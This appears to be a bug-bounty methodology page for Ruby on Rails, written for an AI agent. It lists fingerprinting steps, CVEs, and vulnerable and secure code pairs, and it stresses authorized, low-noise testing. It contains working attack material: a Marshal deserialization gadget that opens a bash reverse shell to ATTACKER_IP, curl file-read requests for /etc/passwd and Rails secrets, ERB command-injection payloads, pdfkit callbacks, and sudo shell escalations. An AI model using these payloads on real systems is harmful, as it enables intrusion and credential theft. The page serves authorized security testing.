---
technology: "Ruby on Rails"
kind: bug-bounty-methodology
audience: ai-agent
family: web-platforms
layer: full-stack Ruby web framework attack method
version: 1.1
source: "corpus-mined + upstream-verified (advisories listed in ruby-on-rails.md provenance)"
provenance: "chains distilled from the same gated corpus as the overview page plus upstream advisories; CVE numbers, version gates, and gadget mechanics verified against primary sources before writing. Companion page: [[ruby-on-rails]]. Enrichment pass (2026-12-02): added a triage table, VULNERABLE/SECURE code pairs, current-year Rails/Rack advisory coverage (Active Storage analyzer RCE, Strong Parameters each_key bypass, RemoteIp Forwarded spoofing, Rack::Directory traversal), noise/scope discipline, a verified CVE quick table, a falsifiable-claims coverage closeout, and a References trail. Sources consulted and verified: official Rails release announcements (rubyonrails.org 2026-03-23 for 7.2.3.1/8.0.4.1/8.1.2.1 and 2026-11-04 for 8.0.5.2/8.1.4.1), GitHub Security Advisories (GHSA-mxw3-3hh2-x2mh, GHSA-wm3x-v3qw-4jh3, GHSA-f3w6-w445-fwh9, GHSA-v924-7rp8-4mxh, GHSA-9xrj-h377-fr87, GHSA-2gff-2mmg-m73p, GHSA-x6mj-8jx9-qhqv, GHSA-pgm4-439c-5jp6), NVD/RubySec/OSV records, and the Rack CHANGELOG."
last-refresh: 2026-12-02
---

# Ruby on Rails — bug-bounty methodology

Companion overview: [[ruby-on-rails]]. Phase order matters: the version/repo oracle comes first because most of what follows is version- or config-gated.

**In scope:** the Rails stack proper and the immediately adjacent Ruby web surface the same chains travel — ActionPack/ActionView/ActiveRecord/ActiveStorage, Rack underneath, WEBrick/Sinatra-class apps, ERB rendering, Psych YAML, bundler, and the common companion gems (pdfkit, image/video processors). Where a bug class is framework-independent the phase says so.

**Out of scope here:** the self-hosted Rails platforms that carry their own unit — GitLab lives in [[gitlab]], not here.

**Audience and discipline:** authorized testing only. Every technique below is single-request and low-volume by default; deserialization, upload-to-RCE, and SSRF primitives are *state-changing* and gated to the moment you have written permission to fire them. Read the whole `## Noise and scope discipline` section before you touch cache writes, uploads, or payload delivery — the Rails primitives here are unusually easy to turn destructive.

### Where the money is (triage priority)

Work top-down on a fresh target; the top three are where Rails pays.

| Priority | Class | Typical Rails shape | Typical severity |
|---|---|---|---|
| 1 | `secret_key_base` → cookie-forge RCE | leaked `config/secrets.yml` / `master.key` / `credentials.yml.enc`, or any file-read that reaches them | Critical |
| 2 | Deserialization at the cache/session edge | `Rails.cache.fetch(key, raw: true)` around user bytes (CVE-2020-8165); Marshal session/flash cookies once `secret_key_base` is known | Critical |
| 3 | Active Storage upload → file read / RCE | ImageMagick-coder abuse on attach (CVE-2026-122006); extension-selected ffmpeg/ImageMagick decoders (CVE-2026-126186); DiskService key traversal (CVE-2026-33195) | Critical–High |
| 4 | Mass assignment | `params.permit!`; the `each_key` strong-parameters bypass (CVE-2026-126081); nested/smuggled params | Critical |
| 5 | File / content disclosure | `render file:` format-pick (CVE-2019-5418); download-param traversal; `Rack::Directory` sibling-prefix listing (CVE-2026-22860) | High |
| 6 | ERB / SSTI | user input surviving into a template render — any Ruby web app | Critical |
| 7 | Proxy, header, and cache trust | `RemoteIp` `Forwarded`-header spoofing (CVE-2026-126083); session-cookie leak through a shared cache (CVE-2026-126077) | Medium–High |
| 8 | Dependency RCE / SSRF | pdfkit URL command injection (CVE-2022-25765); any "fetch this URL" feature | High |
| 9 | Verbose errors / version oracle | stack traces printing the Rails+Ruby version; debug-exception XSS in dev (CVE-2026-33167) | Low–Info |

Phases 1–2 build the target map and the version oracle that gates everything else; Phases 3–6 are where most payouts come from; Phases 7–9 round out coverage and post-exploitation.

## Phase 1 — Fingerprint the stack

Signatures that identify Rails (or its Ruby-web neighborhood) before any exploit:

- Response headers: `X-Runtime`, `X-Request-Id` on static pages; `Server: nginx/... + Phusion Passenger` or `X-Powered-By: Phusion Passenger` (Passenger = Ruby app server, nginx fronting).
- Cookie names: anything ending `_rails_session` (the prefix is the app name); the value is a long Base64 blob (Marshal + AES-HMAC).
- Forms: hidden `authenticity_token` field in every POST form (CSRF token — Rails fingerprint, and a value you must replay in crafted requests).
- Assets: `/packs/js/application-<digest>.js` (Webpacker/Propshaft fingerprinted assets); `config.ru`, `Gemfile`, `Gemfile.lock`, `.ruby-version` in any leaked directory listing.
- Error pages / stack traces: unhandled exceptions print `Rails version: X.Y.Z` and the Ruby revision — record both.
- Sibling services: check every open port for **gitweb** — a gitweb listing of the app's own repo is the cheapest full-source disclosure there is (`config.ru` → `run` line names the app; `Gemfile` → exact framework and gem pins).
- Footer strings: `Powered by WEBrick` marks the lighter Ruby web stack — everything ERB/Psych/bundler below applies, full-Rails machinery (sessions, cache stores) may not.

Commands that confirm the stack and pin the version in one pass:

```bash
# Headers: X-Runtime/X-Request-Id are the baseline Rails tells; Passenger stamps the server line
curl -sI https://example.com/ | grep -iE 'x-runtime|x-request-id|server|x-powered-by'
# -> X-Runtime: 0.013228
# -> X-Request-Id: 8f3c...  (hex request id on even static pages)
# -> Server: nginx/1.24.0 + Phusion Passenger 6.0.20

# The session cookie name is the app name; the value is a long Base64 Marshal+AES-HMAC blob
curl -sI https://example.com/ | grep -i set-cookie
# -> Set-Cookie: _myapp_session=dBJQ...--a1b2...; path=/; HttpOnly; SameSite=Lax

# Force a 404/500 and read the version oracle out of the exception page (dev-shaped targets)
curl -s https://example.com/this-route-does-not-exist | grep -iE 'rails|ruby [0-9]'
# -> Rails version: 8.0.4   Ruby version: ruby 3.3.5 (2024-...) [x86_64-linux]
```

Evidence to capture: the `Set-Cookie` name and the `X-Runtime` header verbatim (the fingerprint), plus any `Rails version:`/`Ruby version:` line (the oracle). A missing `SameSite`/`Secure` flag on the session cookie is itself a note for the report (and in 8.x a patched advisory — CVE row below). Record whether the version came from a verbose error (reliable) or was only inferred from asset digests/behaviour (soft — say so).

Decision point: exact Rails version known? That number decides which deserialization and file-read paths apply. Version unknown? Chase the repo/source leak first. Rack major version matters independently of Rails — several current-year bugs (`RemoteIp` spoofing, `Rack::Directory` traversal) gate on Rack 3 vs 2, so pin Rack too when a `Gemfile.lock` is reachable.

## Phase 2 — Source and config loot (when any file read or repo access exists)

Priority order for files, from highest value down:

1. `config/secrets.yml` / `config/master.key` + `config/credentials.yml.enc` — `secret_key_base` turns cookie forging into RCE.
2. `Gemfile` + `Gemfile.lock` — exact pins (`gem 'rails', '= 5.2.2.1'`); grep the lock for known-bad gems.
3. Controllers/models — grep the app for the dangerous idioms:
   - `raw: true` inside `Rails.cache.fetch` — CVE-2020-8165 setup (Phase 3).
   - `ERB.new` or template render over user input — SSTI (Phase 4).
   - `params.permit!` — mass assignment (Phase 6).
   - `render file:` — CVE-2019-5418 pairing (Phase 5).
   - `YAML.load` / `Psych.load` (not `safe_load`) on any file a low-privilege user can write — gadget chain (Phase 8).
4. Database files: `db/development.sqlite3` in dev-shaped deployments — the `schema_migrations`/`ar_internal_metadata` tables confirm ActiveRecord; the `users` table's `password_digest` column is bcrypt; crack with john or hashcat (mode 3200) against rockyou.
5. `~/.bundle/config` — bundler embeds gem-source credentials as `BUNDLE_HTTPS://RUBYGEMS__ORG/: "user:password"` — a real reuse vector.
6. Backups: `/var/backups/dump_*.sql` (pg_dump) — same `password_digest` loot.

Precondition: you have a file-read primitive (Phase 5), repo access (gitweb sibling), or a directory listing. Grep the loot with a single pass once you have the tree:

```bash
# The one file that turns everything else into RCE — never paste its value into a report
grep -R --include='*.yml*' -nE 'secret_key_base|master.key' config/ 2>/dev/null
# The dangerous idioms, mapped to their phase:
grep -RnE 'raw:\s*true|ERB\.new|params\.permit!|render file:|YAML\.load|Psych\.load|each_key' app/ lib/
# -> app/controllers/users_controller.rb:41:  Rails.cache.fetch(k, raw: true) do   # Phase 3
# -> app/controllers/users_controller.rb:88:  params.permit!                        # Phase 6
```

Decision point: `secret_key_base` recovered? Skip straight to session-cookie forging (Phase 3 fallback) — it is the shortest path to RCE and does not need a `raw: true` sink. No key but a `raw: true` write exists? Run the cache gadget. Neither? The loot phase still pays: `password_digest` bcrypt hashes crack and reuse to SSH.

Evidence to capture: the path and line of each dangerous idiom (not the full file), the exact gem pins from `Gemfile.lock`, and — for any credential — a redacted proof (first/last four chars, length) rather than the live secret. State-changing note: reading these files is passive; *using* a recovered `secret_key_base` to forge a session is a state-changing action, gated to explicit authorization.

## Phase 3 — Cache-store deserialization (CVE-2020-8165)

Upstream facts (verified, GitHub Advisory GHSA-2p68-f74v-9wc6 + rubyonrails-security): ActiveSupport's MemCacheStore and RedisCacheStore unmarshal user-provided objects; affected Rails 5.0.0–5.2.4.2 and 6.0.0–6.0.3; patched in 5.2.4.3 and 6.0.3.1. The backend store (see [[redis]]) is irrelevant — the bug is the unmarshalling in ActiveSupport.

Chain, as it runs in the field:

```ruby
# vulnerable controller code you are looking for:
Rails.cache.fetch("username_#{session[:user_id]}", raw: true) do
  params[:user][:username]        # your bytes, stored "raw"
end

# craft the Marshal payload (irb) — the classic gadget:
payLoad = "\x04\x08" +
  "o:\x40ActiveSupport:\x3ADeprecation\x3ADeprecatedInstanceVariableProxy" +
  "\x09:\x0E@instanceo:\x08ERB\x08:\x09@srcI\"" +
  "`/bin/bash -c \"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\"`" +
  "\x06:\x06ET:\x0E@filenameI\"\x01x\x06;\x09T:\x0C@linenoi\x00:\x0C@method:\x0Bresult:" +
  "\x09@varI\"\x0C@result\x06;\x09T:\x10@deprecatorI" +
  "\x1FActiveSupport:\x3ADeprecation\x00\x06;\x09T"
puts URI.encode_www_form(payload: payLoad)   # URL-encode for transport
```

Delivery: any parameter that lands in a `raw: true` cache write — a profile-update form field is the canonical one. POST it (keep the `authenticity_token`, `_method=patch` on Rails form routes). The gadget fires when the cached entry is read back: `DeprecatedInstanceVariableProxy` calls `ERB#result`, whose `@src` is your backticked command. Catch with a listener (`nc -lvnp 4444`).

Fallback if no `raw: true` exists: a leaked `secret_key_base` plus a Marshal session/cookie gives the same gadget without the cache — target `experimentation_subject_id`-style cookie keys.

The fix pattern, so you can recognise a patched target and write the remediation:

```ruby
# VULNERABLE — user bytes stored raw, unmarshalled on read (CVE-2020-8165 shape)
Rails.cache.fetch("username_#{session[:user_id]}", raw: true) do
  params[:user][:username]
end

# SECURE — drop raw:, let ActiveSupport serialize/deserialize its own typed entry,
#          and run a patched ActiveSupport (>= 5.2.4.3 / >= 6.0.3.1)
Rails.cache.fetch("username_#{session[:user_id]}") do
  params[:user][:username].to_s
end
```

Decision point / version gate: confirm the range before firing. CVE-2020-8165 affects Rails 5.0.0–5.2.4.2 and 6.0.0–6.0.3; patched in 5.2.4.3 and 6.0.3.1. A 6.1+ target is not vulnerable to the cache-store path — pivot to the `secret_key_base` fallback instead of burning a payload.

Evidence to capture: the controller snippet showing `raw: true` around a user value, the Rails/ActiveSupport version, and your catch (listener connection timestamp + the single request that delivered the payload). **Noise discipline:** a Marshal gadget that lands is remote code execution — fire exactly one, to a callback you control (`nc -lvnp`, or a benign `id`/DNS beacon), never a loop or a destructive command. A cached poisoned entry persists and can fire on *other users'* reads; prefer a payload that proves execution without altering app state, and flag the cache key you wrote so the triager can purge it.

## Phase 4 — ERB template injection (framework-independent Ruby class)

Works on any Ruby app that renders ERB from user input — WEBrick and Sinatra apps included. The filter-bypass lore is the value here:

- Probe: submit `<%= 7*7 %>` — reflected `49` (or an arithmetic result in the output) confirms evaluation.
- Filters that block `<%=` fall to URL-encoding in the request body: `category1=test%0A%3C%25%3D+IO.popen(%22sleep+10%22).readlines()%25%3D` — the `%0A` newline splits the payload off the logged prefix, `%3C%25%3D` is `<%=`.
- Confirm blind with a time delay (`IO.popen("sleep 10")`), then swap in `IO.popen("...").readlines()` for command output or a reverse shell.

```bash
# Arithmetic probe first — never jump to command exec on an unconfirmed sink
curl -s https://example.com/preview --data-urlencode 'name=<%= 7*7 %>'
# -> ...49...        reflected product == evaluation confirmed

# Blind time-delay confirmation (10s) once the probe reflects
time curl -s https://example.com/preview \
  --data-urlencode 'name=<%= IO.popen("sleep 10").readlines() %>'
# -> real  0m10.1s   measurable delay == command execution
```

```ruby
# VULNERABLE — user string compiled as template source
ERB.new(params[:name]).result(binding)          # or render inline: params[:name]

# SECURE — data is data: render a fixed template, pass the value as a local
render inline: "Hello <%= name %>", locals: { name: params[:name] }
# better: a real .html.erb with <%= @name %> and no user-controlled template text
```

Decision point: the `7*7` → `49` reflection is the only confirmation worth escalating on. If it does not reflect, the sink is not ERB — stop, do not escalate to `IO.popen`. Evidence to capture: the arithmetic probe request/response showing `49`, then one timed blind request (the measured delay) as proof of execution. **Noise discipline:** confirm with arithmetic and a single `sleep`, not a shell — RCE PoCs are one benign command (`id`), captured once.

## Phase 5 — File-read patterns

- CVE-2019-5418 (Action View, verified against the rubyonrails-security post): any controller calling `render file:` without an explicit format lets a crafted `Accept` header pick the file rendered — `Accept: ../../../../etc/passwd{{`. Fixed in 6.0.0.beta3/5.2.2.1/5.1.6.2/5.0.7.2/4.2.11.1; `render file: ..., formats: [:html]` is the backport. Read `config/secrets.yml` first, then `config/master.key`.
- API-era variant: download/export endpoints like `GET /download?filename=<value>` — filenames are app-generated tokens, but the parameter is still worth `../` traversal and absolute-path probes; blind-verify by requesting a value you control the bytes of (upload then download).

```bash
# CVE-2019-5418: the format-pick file read — the trailing {{ is the known trigger
curl -s https://example.com/users/1 -H 'Accept: ../../../../../../etc/passwd{{'
# -> root:x:0:0:root:/root:/bin/bash ...   arbitrary file contents in the body
# Read the money files in order once it lands:
curl -s https://example.com/users/1 -H 'Accept: ../../../../config/secrets.yml{{'
curl -s https://example.com/users/1 -H 'Accept: ../../../../config/master.key{{'
```

Version gate (CVE-2019-5418, ActionView): fixed in 6.0.0.beta3 / 5.2.2.1 / 5.1.6.2 / 5.0.7.2 / 4.2.11.1; the backport fix is `render file: ..., formats: [:html]`. Confirm the target predates the patch before sending — this is a single crafted request, so one probe tells you.

### Phase 5b — Active Storage as the file-read/RCE surface (current-year)

Modern Rails apps (API-flavoured, React-fronted) rarely call `render file:` — they attach uploads through Active Storage, and in 2026 that became the richest file-read-to-RCE surface on the stack. Three distinct, verified bugs, all requiring only that the app accepts uploads from untrusted users. The version floor is the same for the two headline ones: **fixed in 8.1.4.1 and 8.0.5.2** (2026-11-04 release); the path-traversal one was fixed earlier (2026-03-23).

**(1) DiskService blob-key path traversal — CVE-2026-33195 / GHSA-9xrj-h377-fr87.** `ActiveStorage::Service::DiskService#path_for` built the on-disk path from the blob key without confirming it stayed inside the storage root, so a key containing `../` reads, writes, or *deletes* files outside it. Blob keys are meant to be framework-generated and trusted — the app is only exposed if it lets user input become a key (custom key assignment, imports, a key passed in a param).

```ruby
# VULNERABLE shape — user value becomes the blob key
ActiveStorage::Blob.create_and_upload!(io: io, filename: name, key: params[:key])
# a key of "../../../../etc/cron.d/x" escapes /var/.../storage on an unpatched DiskService

# SECURE — never assign keys from input; run >= 8.1.2.1 / 8.0.4.1 / 7.2.3.1,
#          which anchor path_for inside the root
ActiveStorage::Blob.create_and_upload!(io: io, filename: name)   # framework generates the key
```

Affected: activestorage `>= 8.1, < 8.1.2.1`; `>= 8.0, < 8.0.4.1`; `< 7.2.3.1`. Decision point: only pursue where you can influence a blob key — otherwise this is not reachable. **State-changing:** the write/delete side is destructive; demonstrate with a *read* (or a benign canary filename) only, under explicit authorization.

**(2) ImageMagick-coder abuse on attach — CVE-2026-122006 / GHSA-f3w6-w445-fwh9 (Critical, CVSS 9.8).** Active Storage's ImageMagick analyzer runs *at attach time* and did not restrict any ImageMagick coders. ImageMagick selects a coder from file *content*, and several coders (MSL, label/`@filename` indirection, Ghostscript-backed, remote-fetch) act on files named inside the image — so a crafted upload drives arbitrary file **write** (and, on the Disk service, file **read** that returns readable files like `secret_key_base` through the processing path). File read of `secret_key_base` chains straight back to Phase 3's cookie-forge RCE.

Preconditions (all): `config.active_storage.variant_processor = :mini_magick` (the default under `load_defaults 6.1` or earlier); an ImageMagick `policy.xml` that does not already deny those coders (the stock Debian/Ubuntu policies do not); and untrusted uploads. No variant/preview/`analyze` call is needed — attaching the file is enough. Fix ships a restrictive `policy.xml` wired via `MAGICK_CONFIGURE_PATH` and requires `mini_magick >= 5.1`.

**(3) Extension-selected decoder abuse — CVE-2026-126186 / GHSA-v924-7rp8-4mxh (High, CVSS 8.8).** `ActiveStorage::Blob#open` wrote the blob to a tempfile that kept the *uploaded filename's extension*, and that path went to `ffprobe`/`ffmpeg` (video/audio analyzers, video previewer) and ImageMagick (image analyzer). Those tools pick a decoder from the extension when content does not self-identify. With an FFmpeg built `--enable-avisynth`, a `.avs` upload is evaluated as a script — file disclosure through the generated preview, or loading an attacker-supplied native library → RCE in the FFmpeg process. The attacker controls both the filename extension and the declared content-type. The fix keeps the extension only when Marcel maps it to the recorded content-type.

```bash
# Probe shape (authorized upload endpoints only): the filename extension is the payload
curl -s https://example.com/uploads -H "Authorization: Bearer $TOKEN" \
  --form-string 'file=@payload;filename=x.avs;type=video/x-msvideo'
# watch for: a generated preview that leaks file contents, an outbound callback,
# or a worker error naming ffprobe/convert — any one is the signal
```

Decision point: these fire only if the app analyzes/previews uploads (default on attach for audio/video) or processes images with ImageMagick. If attachments are stored but never processed, (2) and (3) are not reachable — confirm processing happens (a returned thumbnail, a populated `metadata` column, a preview URL) before investing. Evidence to capture: the single crafted upload, the observable effect (preview contents, one callback hit, or the worker error line), and the recorded content-type vs. extension mismatch. **State-changing / noise:** one upload, benign payload (a DNS/HTTP canary, not a reverse shell), and do not re-upload at volume — the analyzer runs server-side work per attach.

## Phase 6 — Mass assignment

Rails' strong parameters protect exactly what developers enumerate. Find the opt-outs:

- `params.permit!` in a controller (grep for it) whitelists every key — if the model has a `role`/`admin`/`is_admin` column, a password-change or profile-update request carrying `user[role]=administrator` sets it. Verified field instance: Camaleon CMS before 2.9.1, CVE-2025-2304 — the `updated_ajax` method of UsersController accepted unfiltered parameters, escalating a self-service password change to admin.
- Softer variant: nested params (`password[role]`) smuggled into an update that only expects `password[current]/[new]`.
- Enumerate columns first: leak the schema (Phase 2, SQLite/`ar_internal_metadata`) so you know which attribute names exist before guessing.
- Framework-level bypass (current-year): **CVE-2026-126081 / GHSA-wm3x-v3qw-4jh3** (actionpack, High, CVSS 7.5). `ActionController::Parameters#each_key` called *with a block* delegated to the internal `HashWithIndifferentAccess` and returned that plain hash — which does not respond to `permitted?`, so Active Model mass assignment accepts it without raising `ForbiddenAttributesError`. It is the incomplete-fix sibling of CVE-2020-8164 (which fixed `each`/`each_pair`/`each_value` but left `each_key`). The app is exposed only if it passes the *return value* of `each_key(&block)` into `new`/`assign_attributes`/`update`; Rails itself never does. Affected: `>= 8.1.0.beta1, < 8.1.4.1` and `< 8.0.5.2`; fixed 8.1.4.1 / 8.0.5.2.

```ruby
# VULNERABLE — the return value of each_key(&blk) is an unprivileged hash, authority lost
model.update(params.require(:user).each_key { |k| audit(k) })   # permitted? == NoMethodError-shaped bypass

# SECURE — call each_key for its side effect only; pass the permitted Parameters onward
permitted = params.require(:user).permit(:name, :email)
permitted.each_key { |k| audit(k) }
model.update(permitted)
```

Black-box test it the same way as `permit!`: send a privileged attribute (`user[role]=administrator`, `user[admin]=true`) on a profile/password update and confirm the column actually changed (re-read `/users/me` or the profile). Evidence: the request carrying the privileged key, and the before/after proof that the attribute flipped — a 200 alone is not the finding, the state change is.

## Phase 7 — Web-tier and dependency bugs in Ruby apps

- pdfkit (URL→PDF services, fingerprinted by the PDF `Creator: Generated by pdfkit vX.Y` metadata tag): CVE-2022-25765, command injection — the URL passed to pdfkit is not sanitized before it reaches a shell for wkhtmltopdf; versions before 0.8.7.2 wrap URL bytes in backticks and execute. Test by feeding the converter a URL you host with backtick-wrapped callbacks (`http://ATTACKER_IP/` + encoded metacharacters) and watch your listener.
- SSRF equivalents: any "fetch this URL" Ruby feature is a direct internal-network probe.

## Phase 8 — Post-shell Ruby paths (the language as the privesc surface)

- `sudo -l` listing `/usr/bin/gem`: `sudo gem open -e "/bin/sh -c /bin/sh" rdoc` (gem's editor option executes).
- Root-run Ruby scripts that read YAML: replace the readable `dependencies.yml` with the Psych gadget chain (objects `Gem::Installer`, `Gem::SpecFetcher`, `Gem::Requirement`, `Gem::Package::TarReader`, `Net::WriteAdapter` terminating in `!ruby/module 'Kernel'` + `method_id: :system` with the command in `git_set`) — unsafe `YAML.load` executes on parse.
- `sudo facter` (or any root-run tool with a plugin dir): `echo 'import os; os.system("/bin/bash")'`-class Ruby custom facts in `--custom-dir`, run as root.
- TOTP-protected sudo: `~/.google_authenticator` holds the seed; `oathtool -b --totp '<seed>'` generates the code.

## Phase 9 — Proxy, header, and cache trust (current-year surface)

The 2026 Rails/Rack advisory wave is heavy on trust-boundary bugs — identity derived from client-supplied headers, and secrets leaked through shared caches. All are low-volume, mostly single-request, and observable from outside.

**`RemoteIp` `Forwarded`-header spoofing — CVE-2026-126083 / GHSA-2gff-2mmg-m73p.** Since Rails 8.1.0, `request.remote_ip` derives from `Rack::Request#forwarded_for`, which **under Rack 3** reads the RFC 7239 `Forwarded` header ahead of `X-Forwarded-For`. The spoofing guard only checks `Client-Ip`, so a client-supplied `Forwarded` header is not caught. Behind a proxy that appends to `X-Forwarded-For` but passes `Forwarded` through unchanged, the attacker sets the IP the app reports — bypassing IP allowlists, IP-keyed rate limits (including the default `by:` of Rails' `rate_limit`), and audit logs. Affected: Rails 8.1.0–8.1.4 on Rack 3; fixed 8.1.4.1. Pin both Rails *and* Rack before pursuing — on Rack 2 the `Forwarded` precedence does not apply.

```bash
# Does a chosen Forwarded header change the IP bucket the app uses?
# Signal: an IP-keyed rate limit your real address exhausted resets under a forged header
for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code}\n' \
  https://example.com/login -H 'Forwarded: for=198.51.100.23' \
  --data-urlencode 'email=a@example.com' --data-urlencode 'password=x'; done
# -> 200,200,200,...  (no 429 where your real IP would have been throttled)
```

**Session-cookie leak through a shared cache — CVE-2026-126077 / GHSA-x6mj-8jx9-qhqv.** With cookie rotation (`config.action_dispatch.cookies_rotations`) or `cookies_serializer = :hybrid` set, reading a legacy-format session cookie re-stages the upgraded cookie and emits `Set-Cookie` *without honouring the skip flag* that Active Storage proxy responses set — so a response marked `Cache-Control: public, immutable` ships a `Set-Cookie`. A shared cache/CDN then stores one user's session cookie and serves it to others (hijacking), or an attacker primes the cache with their own (fixation). Needs: Active Storage proxy mode, one of those two cookie-upgrade settings, and a shared cache that stores `Set-Cookie` on public responses. Fixed 8.1.4.1 / 8.0.5.2.

```bash
# Detect: a proxy-blob response that carries both a Set-Cookie and a public, cacheable header
curl -sI https://example.com/rails/active_storage/blobs/proxy/... \
  -b '_myapp_session=<legacy-format-cookie>' | grep -iE 'set-cookie|cache-control'
# -> Set-Cookie: _myapp_session=...   AND   Cache-Control: public, immutable   == reportable
```

**`Rack::Directory` sibling-prefix traversal — CVE-2026-22860 / GHSA-mxw3-3hh2-x2mh (High, CVSS 7.5).** Rack's directory-listing middleware checked containment with a raw string prefix (`expanded.start_with?(root)`) with no path-separator boundary, so a sibling directory whose name begins with the root's name is listable — root `/var/www/root` exposes `/var/www/root_backup`. Information disclosure (listings, not file contents), remote and unauthenticated. Affected rack `< 2.2.22`, `>= 3.0.0.beta1 < 3.1.20`, `>= 3.2.0 < 3.2.5`; fixed 2.2.22 / 3.1.20 / 3.2.5 (the 3.2.5 release also fixed an XSS-via-filename in the same listing, CVE-2026-25500). Only reachable where `Rack::Directory` is actually mounted — uncommon in production Rails, but seen on asset/static mounts and misconfigured racks.

Evidence to capture across this phase: the single request with the forged/crafted header and the observable divergence (IP bucket reset, a cached `Set-Cookie`, a sibling-directory listing). Frame impact precisely — `RemoteIp` spoofing is a control bypass, not RCE; the cache leak's impact is "a cached response hands a session to the wrong user", which is the hijack. **Noise discipline:** the rate-limit probe is the one place you send a small burst — keep it to a handful (5–8) of requests, enough to show the counter moved, never a flood.

## Tool quick reference

- Fuzzing/content: ffuf or gobuster with directory wordlists, plus `SecLists/Discovery/Web-Content/raft-*` for Rails-y paths (`/admin`, `/login`, `/users`).
- Hash cracking: john (`--wordlist=rockyou`, bcrypt) or hashcat `-m 3200`.
- Marshal payload crafting: plain irb + `URI.encode_www_form`; listener `nc -lvnp`.
- TOTP: oathtool.

## Disclosure notes

Cache deserialization and mass-assignment reports should attach the controller snippet (`raw: true` / `permit!`) and the affected version range; ERB injection reports should show the arithmetic probe. Session-cookie RCE reports must never include a live `secret_key_base` — mask it.

## Noise and scope discipline

Rails hands you primitives that are trivial to turn destructive. What NOT to do at volume:

- **One payload, not a loop.** The Marshal cache gadget, the Active Storage analyzer bugs, and ERB injection are all RCE. Fire a single benign proof (`id`, a DNS/HTTP canary) to a callback you own. A cached poisoned entry can fire on *other users'* reads — prefer a payload that proves execution without altering app state, and name the key/row you touched so it can be purged.
- **Prove with a read, demonstrate writes only under authorization.** DiskService traversal and ImageMagick-coder abuse can write/delete files. Demonstrate the *read* side (or a benign canary filename); never delete or overwrite to prove a point.
- **Never exfiltrate the whole table.** A single `password_digest` row and one cross-account object prove BOLA/mass-assignment — dumping the users table is out of scope and often illegal. Crack hashes you already hold locally; do not harvest more than the PoC needs.
- **Rate-limit probes stay small.** The only place a small burst is justified is showing an IP-keyed counter moved (5–8 requests). Everything else is single-request. No parallel floods, no parser-exhaustion DoS unless explicitly permitted and monitored.
- **Mask secrets in reports.** Redact `secret_key_base`, `master.key`, and any live credential to length + first/last four chars. A live key in a report is a second incident.
- **Clean up.** Delete test uploads and test accounts; flag any cache key, blob, or row you wrote.

## Verified CVE quick table

Weighted to current-year advisories (verified against the GitHub Security Advisory Database and the official Rails release announcements, 2026). Pre-2025 rows are one-line context — the techniques above, not the CVE numbers, are the product.

| Component | CVE / GHSA | Problem (attacker view) | Fixed |
|---|---|---|---|
| activestorage 8.1.0.beta1–<8.1.4.1, <8.0.5.2 | CVE-2026-122006 / GHSA-f3w6-w445-fwh9 (CVSS 9.8) | ImageMagick analyzer runs at attach with no coder policy → crafted upload drives arbitrary file write, and file read (Disk) returning `secret_key_base` → RCE pivot | 8.1.4.1, 8.0.5.2 |
| activestorage 8.1.0.beta1–<8.1.4.1, <8.0.5.2 | CVE-2026-126186 / GHSA-v924-7rp8-4mxh (CVSS 8.8) | Tempfile keeps the uploaded extension → ffprobe/ffmpeg/ImageMagick pick a decoder by extension; `.avs` under AviSynth-enabled FFmpeg → file read / RCE | 8.1.4.1, 8.0.5.2 |
| actionpack 8.1.0.beta1–<8.1.4.1, <8.0.5.2 | CVE-2026-126081 / GHSA-wm3x-v3qw-4jh3 (CVSS 7.5) | `Parameters#each_key(&blk)` returns a bare hash lacking `permitted?` → strong-parameters mass-assignment bypass (incomplete fix of CVE-2020-8164) | 8.1.4.1, 8.0.5.2 |
| rails 8.1.0–8.1.4 on Rack 3 | CVE-2026-126083 / GHSA-2gff-2mmg-m73p (CVSS 7.4) | `RemoteIp` reads the client `Forwarded` header ahead of `X-Forwarded-For`; guard checks only `Client-Ip` → `remote_ip` spoofing, IP-allowlist/rate-limit/audit bypass | 8.1.4.1 |
| actionpack+activestorage 8.1.0–<8.1.4.1, <8.0.5.2 | CVE-2026-126077 / GHSA-x6mj-8jx9-qhqv | Upgraded session cookie emitted on a `public, immutable` Active Storage proxy response → shared cache stores/serves it (session hijack/fixation) | 8.1.4.1, 8.0.5.2 |
| rack <2.2.22, 3.0.0.beta1–<3.1.20, 3.2.0–<3.2.5 | CVE-2026-22860 / GHSA-mxw3-3hh2-x2mh (CVSS 7.5) | `Rack::Directory` containment is a raw string prefix → a sibling dir sharing the root's name is listable (info disclosure) | 2.2.22, 3.1.20, 3.2.5 |
| activestorage 8.1–<8.1.2.1, 8.0–<8.0.4.1, <7.2.3.1 | CVE-2026-33195 / GHSA-9xrj-h377-fr87 | `DiskService#path_for` not anchored to the storage root → a blob key with `../` reads/writes/deletes outside it (reachable only where user input becomes a key) | 8.1.2.1, 8.0.4.1, 7.2.3.1 |
| actionpack 8.1–<8.1.2.1 | CVE-2026-33167 / GHSA-pgm4-439c-5jp6 | Debug-exceptions page does not escape the exception message → XSS when `consider_all_requests_local` is on (dev default) | 8.1.2.1 |
| rack 3.2.0–<3.2.5 | CVE-2026-25500 | XSS via a malicious filename rendered in `Rack::Directory`'s index | 3.2.5 |
| ActiveSupport cache stores (5.0–5.2.4.2, 6.0–6.0.3) | CVE-2020-8165 / GHSA-2p68-f74v-9wc6 | `raw: true` cache entry unmarshalled on read → Marshal gadget RCE (Phase 3) | 5.2.4.3, 6.0.3.1 |
| ActionView (≤6.0.0.beta2 and the 5.x/4.2 line) | CVE-2019-5418 | `render file:` without a format lets a crafted `Accept` header pick the file rendered (Phase 5) | 5.2.2.1 / 5.1.6.2 / 5.0.7.2 / 4.2.11.1 |
| pdfkit <0.8.7.2 | CVE-2022-25765 | URL passed to wkhtmltopdf reaches a shell in backticks → command injection (Phase 7) | 0.8.7.2 |
| Camaleon CMS <2.9.1 | CVE-2025-2304 | `UsersController#updated_ajax` mass-assignment → self-service password change escalates to admin (Phase 6) | 2.9.1 |

Verify the deployed stack, not the repo: `Gemfile.lock` and container images can pin stale `rails`/`rack`/`activestorage`/`mini_magick` wheels long after a `Gemfile` looks current. Rack major version is its own gate — several rows above apply only on Rack 3.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked hard and could not break is evidence; a ticked checkbox is not. For each, record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The app deserializes a string you chose (cache or session) | no `raw: true` user-value sink exists and no `secret_key_base` is recoverable (Phases 2–3) |
